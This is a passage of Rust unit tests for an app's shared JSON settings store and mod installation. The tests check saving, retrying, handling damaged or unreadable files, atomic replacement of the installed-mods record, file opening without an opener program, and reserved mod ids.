        assert!(store.saved().recv_blocking().unwrap().is_err(), "nothing new was set, but it is still not saved");
        assert_eq!(store.values["n"], 3);
        assert_eq!(told(&store).len(), 1, "{:?}", told(&store));
        std::fs::remove_dir_all(&path).unwrap();
        let since = std::time::Instant::now();
        while !path.is_file() {
            assert!(since.elapsed() < Duration::from_secs(30), "never tried again");
            std::thread::sleep(Duration::from_millis(50));
        }
        assert_eq!(store.saved().recv_blocking().unwrap(), Ok(()));
        assert_eq!(saved_json(&path), json!({"n": 3}));
        assert_eq!(told(&store).len(), 1);
        // It fails again later: that is news. Closing meanwhile ends, and what works by then is saved.
        std::fs::remove_file(&path).unwrap();
        std::fs::create_dir_all(path.join("inside")).unwrap();
        store.set("n".into(), json!(4));
        assert!(store.saved().recv_blocking().unwrap().is_err());
        assert_eq!(told(&store).len(), 2);
        std::fs::remove_dir_all(&path).unwrap();
        store.finish();
        assert_eq!(saved_json(&path), json!({"n": 4}));
        std::fs::remove_file(&path).unwrap();
        std::fs::create_dir_all(path.join("inside")).unwrap();
        store.set("n".into(), json!(5));
        store.finish();
        assert!(path.join("inside").is_dir());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn saved_answers_only_when_everything_set_before_it_is_in_the_file() {
        let dir = shared_scratch("order");
        let path = dir.join("shared.json");
        let mut store = SharedStore::load(path.clone());
        for round in 0..20 {
            for n in 0..50 {
                store.set("n".into(), json!([round, n, "x".repeat(2000)]));
            }
            store.set(format!("k{round}"), json!(true));
            assert_eq!(store.saved().recv_blocking().unwrap(), Ok(()));
            let file = saved_json(&path);
            assert_eq!((&file["n"][0], &file["n"][1], &file[format!("k{round}")]), (&json!(round), &json!(49), &json!(true)));
        }
        // Asked twice, and by someone who no longer waits.
        store.set("last".into(), json!(1));
        let (first, _) = (store.saved(), store.saved());
        assert_eq!(first.recv_blocking().unwrap(), Ok(()));
        store.finish();
        assert!(told(&store).is_empty());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_shared_file_that_cannot_be_read_is_told_and_never_written_over() {
        let dir = shared_scratch("unreadable");
        let path = dir.join("shared.json");
        let unusable = |store: &mut SharedStore| {
            assert!(store.values.is_empty());
            assert!(store.set("n".into(), json!(1)));
            assert_eq!(store.values["n"], 1, "it counts until the app closes");
            let why = store.saved().recv_blocking().unwrap().unwrap_err();
            assert!(why.contains(&path.display().to_string()), "{why}");
            let told = told(store);
            assert!(told.len() == 1 && told[0].1.contains(&path.display().to_string()), "{told:?}");
        };
        std::fs::write(&path, r#"{"kept":true}"#).unwrap();
        let mut store = {
            let _held = crate::persist::Held::unreadable(&path);
            SharedStore::load(path.clone())
        };
        // Readable again meanwhile, and still not written over: what it holds was never read.
        unusable(&mut store);
        store.finish();
        assert_eq!(saved_json(&path), json!({"kept": true}));
        std::fs::remove_file(&path).unwrap();
        std::fs::create_dir_all(path.join("inside")).unwrap();
        unusable(&mut SharedStore::load(path.clone()));
        assert!(path.join("inside").is_dir());
        // Damaged, and it can't be put aside.
        std::fs::remove_dir_all(&path).unwrap();
        std::fs::write(&path, "{ cut").unwrap();
        let mut store = {
            let _held = crate::persist::Held::irreplaceable(&path);
            SharedStore::load(path.clone())
        };
        unusable(&mut store);
        store.finish();
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "{ cut");
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 1);
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_damaged_shared_file_is_put_aside_whole_and_the_person_is_told_where() {
        let dir = shared_scratch("damaged");
        let path = dir.join("shared.json");
        for bad in [&b""[..], b"{\"kept\":tr", b"\xff\xfe{}", b"\xef\xbb\xbf{\"kept\":true}", b"[]", b"null", &[0; 40]] {
            std::fs::write(&path, bad).unwrap();
            let mut store = SharedStore::load(path.clone());
            let aside = std::fs::read_dir(&dir).unwrap().next().unwrap().unwrap().path();
            assert_eq!(std::fs::read(&aside).unwrap(), bad);
            let said = told(&store);
            assert!(said.len() == 1 && said[0].1.contains(&aside.display().to_string()), "{said:?}");
            store.set("n".into(), json!(1));
            assert_eq!(store.saved().recv_blocking().unwrap(), Ok(()));
            store.finish();
            assert_eq!(saved_json(&path), json!({"n": 1}));
            assert_eq!(std::fs::read(&aside).unwrap(), bad);
            std::fs::remove_file(aside).unwrap();
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_mod_that_awaits_shared_saved_gets_the_answer_or_the_reason() {
        let dir = shared_scratch("mod-asks");
        let path = dir.join("shared.json");
        std::thread::spawn({
            let path = path.clone();
            move || {
                use gpui_shell::HostArguments;
                SHARED.with_borrow_mut(|s| *s = Some(SharedStore::load(path.clone())));
                let host = module(Instance { name: "workspaces".into(), props: Value::Null }, 1);
                let ask = || {
                    let mut answer = host.begin("sharedSaved", &HostArguments::default()).unwrap_or_else(|e| panic!("{}", e.message()));
                    let mut cx = std::task::Context::from_waker(std::task::Waker::noop());
                    for _ in 0..2000 {
                        if let std::task::Poll::Ready(done) = answer.as_mut().poll(&mut cx) {
                            return done;
                        }
                        std::thread::sleep(Duration::from_millis(10));
                    }
                    panic!("no answer");
                };
                set_shared("n".into(), json!(1));
                assert_eq!(ask().map_err(|e| e.message().to_string()), Ok(HostValue::Null));
                assert_eq!(saved_json(&path), json!({"n": 1}));
                std::fs::remove_file(&path).unwrap();
                std::fs::create_dir_all(path.join("inside")).unwrap();
                set_shared("n".into(), json!(2));
                let why = ask().map_err(|e| e.message().to_string()).unwrap_err();
                assert!(why.contains(&path.display().to_string()), "{why}");
                finish_shared();
            }
        })
        .join()
        .unwrap();
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn the_record_of_installed_mods_is_replaced_whole_and_never_written_in_place() {
        let root = std::env::temp_dir().join(format!("h0x-ade-sync-whole-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let (mods, record) = (root.join("mods"), root.join("installed.json"));
        sync_defaults(&mods, &record, &[("a/main.js", b"a1")]).unwrap();
        let before = std::fs::read_to_string(&record).unwrap();
        // A second name for the same file shows a write that would stop half way.
        let same = root.join("same file");
        std::fs::hard_link(&record, &same).unwrap();
        sync_defaults(&mods, &record, &[("a/main.js", b"a2")]).unwrap();
        assert_ne!(std::fs::read_to_string(&record).unwrap(), before);
        assert_eq!(std::fs::read_to_string(&same).unwrap(), before);
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_cut_record_of_installed_mods_calls_no_untouched_mod_edited() {
        fn holds(dir: &Path, text: &str) -> bool {
            std::fs::read_dir(dir).unwrap().flatten().any(|e| if e.path().is_dir() { holds(&e.path(), text) } else { std::fs::read_to_string(e.path()).is_ok_and(|t| t == text) })
        }
        for (i, half) in [true, false].into_iter().enumerate() {
            let root = std::env::temp_dir().join(format!("h0x-ade-sync-cut-{i}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&root);
            let (mods, record) = (root.join("mods"), root.join("installed.json"));
            sync_defaults(&mods, &record, &[("a/main.js", b"a1"), ("b/main.js", b"b1")]).unwrap();
            std::fs::write(mods.join("b/main.js"), "mine").unwrap();
            let text = std::fs::read_to_string(&record).unwrap();
            std::fs::write(&record, if half { &text[..text.len() / 2] } else { "" }).unwrap();
            sync_defaults(&mods, &record, &[("a/main.js", b"a2"), ("b/main.js", b"b2")]).unwrap();
            assert_eq!(std::fs::read_to_string(mods.join("a/main.js")).unwrap(), "a2");
            assert!(holds(&root, "mine"), "an edit is never lost");
            assert!(!mods.join("a-edited").exists(), "nobody edited it (half the record: {half})");
            std::fs::remove_dir_all(&root).unwrap();
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_file_is_not_called_opened_when_there_is_no_program_to_open_it() {
        const CHILD: &str = "H0X_ADE_TEST_NO_OPENER";
        if std::env::var_os(CHILD).is_none() {
            let out = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", "mods::tests::a_file_is_not_called_opened_when_there_is_no_program_to_open_it", "--nocapture"])
                .env(CHILD, "1").env("PATH", "/nonexistent/h0x programs").output().unwrap();
            assert!(out.status.success(), "{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
            return;
        }
        let file = std::env::temp_dir().join(format!("h0x no opener {}.pdf", std::process::id()));
        std::fs::write(&file, "").unwrap();
        let said = [false, true].map(|reveal| open_file(file.to_str().unwrap(), reveal));
        let _ = std::fs::remove_file(&file);
        for why in said {
            assert!(!["", "opened", "revealed", "text"].contains(&why.as_str()), "nothing was opened: {why:?}");
        }
    }
}

#[cfg(test)]
mod reserved_ids {
    #[test]
    fn a_persons_mod_can_never_take_a_frame_id() {
        let root = std::env::temp_dir().join(format!("h0x-ade-reserved-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        for name in ["frame-settings", "frame-consent", "frame-", "framed", "ok"] {
            std::fs::create_dir_all(root.join(name)).unwrap();
            std::fs::write(root.join(name).join("main.js"), "").unwrap();
        }
        let mut people: Vec<String> = super::scan_dir(&root, "").into_iter().map(|f| f.id).collect();
        people.sort();
        assert_eq!(people, ["framed", "ok"]);
        // The app's own pages keep their prefix.
        let frames: Vec<String> = super::scan_dir(&root, "frame-").into_iter().map(|f| f.id).collect();
        assert!(frames.contains(&"frame-ok".to_string()), "{frames:?}");
        std::fs::remove_dir_all(&root).unwrap();
    }
}
